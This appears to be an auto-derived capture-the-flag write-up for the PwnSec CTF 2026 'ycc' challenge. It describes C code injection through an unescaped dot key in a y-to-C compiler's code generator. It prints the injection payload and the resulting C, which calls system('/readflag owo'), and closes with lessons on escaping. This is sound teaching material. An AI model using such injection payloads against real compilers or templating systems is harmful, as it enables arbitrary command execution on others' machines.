# PwnSec CTF 2026 — ycc: C Code Injection via Unescaped Dot Key

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9B3D8AE260CB7D8B`
> Repository: r3b0rnsh4d0ws/ctf-archive
> Original path: writeups/PwnSec-2026/Misc/pwnsec2026_ycc.md
> Source: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/PwnSec-2026/Misc/pwnsec2026_ycc.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Archive
**Difficulty:** 

## Description

A self-hosted y→C compiler ("ycc") with an interactive shell ("ysh"). The eval command compiles user y code with --no-exec --no-io (removing exec/spawn/read_file/write_file/getenv from the *generated program's* scope), then runs the compiled binary. Goal: run /readflag owo (SUID root).

## Concept

C code injection in emit_dot (yfn_45) — the code generator for dot-access expressions (obj.key) concatenates the key raw into generated C code without calling the esc() escape function (which every other codegen path uses): Parser accepts any token after . — parse_postfix (yfn_22) does tv(toks, pos + 1) without type-checking, so a."" produces a dot node whose key is the decoded string content. y lexer decodes escapes — \" → " inside string literals, enabling the breakout.

## Objective

Reproduce the documented solution for PwnSec CTF 2026 — ycc: C Code Injection via Unescaped Dot Key and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability
- Exploit
- Exploit (command 2)
- Exploit (command 3)

## Tools

pwntools, strings

## Phases

### analysis: Vulnerability

C code injection in emit_dot (yfn_45) — the code generator for dot-access expressions (obj.key) concatenates the key raw into generated C code without calling the esc() escape function (which every other codegen path uses): Parser accepts any token after . — parse_postfix (yfn_22) does tv(toks, pos + 1) without type-checking, so a."" produces a dot node whose key is the decoded string content. y lexer decodes escapes — \" → " inside string literals, enabling the breakout.

```c
y_map_get(_m, "");  // KEY NOT escaped
fprintf(stderr, "runtime error: key '' not found\n");  // KEY NOT escaped
```

### exploitation: Exploit

y source: The y lexer decodes the string to KEY = x"); YValue *_pwn = y_mk_null(); system("/readflag owo"); _pwn; }); //. emit_dot generates: The // comments out the rest of the line. Effective C: Compiled and run → system("/readflag owo") → SUID root prints flag.

Documented artifact:
let a = { x: 1 };
a."x\"); YValue *_pwn = y_mk_null(); system(\"/readflag owo\"); _pwn; }); //"

### exploitation: Exploit (command 2)

y source: The y lexer decodes the string to KEY = x"); YValue *_pwn = y_mk_null(); system("/readflag owo"); _pwn; }); //. emit_dot generates: The // comments out the rest of the line. Effective C: Compiled and run → system("/readflag owo") → SUID root prints flag.

```c
({ YValue *_m = y_clone(y_scope_get(scope, "a")); YValue *_v = y_map_get(_m, "x"); YValue *_pwn = y_mk_null(); system("/readflag owo"); _pwn; }); //"); if (!_v) { ... } ... })
```

### exploitation: Exploit (command 3)

y source: The y lexer decodes the string to KEY = x"); YValue *_pwn = y_mk_null(); system("/readflag owo"); _pwn; }); //. emit_dot generates: The // comments out the rest of the line. Effective C: Compiled and run → system("/readflag owo") → SUID root prints flag.

```c
({ YValue *_m = y_clone(y_scope_get(scope, "a")); YValue *_v = y_map_get(_m, "x"); YValue *_pwn = y_mk_null(); system("/readflag owo"); _pwn; });
```

### analysis: Key Command (ysh)

Note: ysh's cmd_eval strips outer quotes, so the payload needs an extra trailing " to keep the y string literal closed.

Documented artifact:
eval "let a = { x: 1 }; a."x\"); YValue *_pwn = y_mk_null(); system(\"/readflag owo\"); _pwn; }); //""

## Lessons Learned

- Sandbox scope vs compiler scope: --no-exec --no-io only strips functions from the generated program's scope.
- The compiler process itself is unsandboxed — its code generator is the real attack surface.
- Audit codegen string concatenation: every place user-controlled strings are concatenated into generated C must escape.
- One missing esc() call = full RCE.
- Parser token-type laxity: parse_postfix accepting any token after .
- (not just identifiers) is what made the string-key injection possible.

## Source

- Repository: `r3b0rnsh4d0ws/ctf-archive`
- Path: `writeups/PwnSec-2026/Misc/pwnsec2026_ycc.md`
- Commit: `554b7511a5aaaa12143fbda0dd6c65a093ca81ad`
- URL: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/PwnSec-2026/Misc/pwnsec2026_ycc.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
